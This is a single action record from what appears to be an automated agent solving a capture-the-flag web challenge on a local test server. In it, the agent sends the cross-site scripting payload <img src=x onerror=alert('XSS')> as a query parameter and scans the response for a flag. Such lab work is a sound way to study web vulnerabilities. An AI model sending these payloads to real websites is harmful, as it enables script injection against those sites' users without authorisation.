# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"改用 img onerror 事件触发 alert('XSS')","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"\u003cimg src=x onerror=alert('XSS')\u003e"},"regexp-match":"solution-text|Fail|flag|XSS","url":"http://127.0.0.1:32848/page"},"identifier":"xss_img_payload"}
```

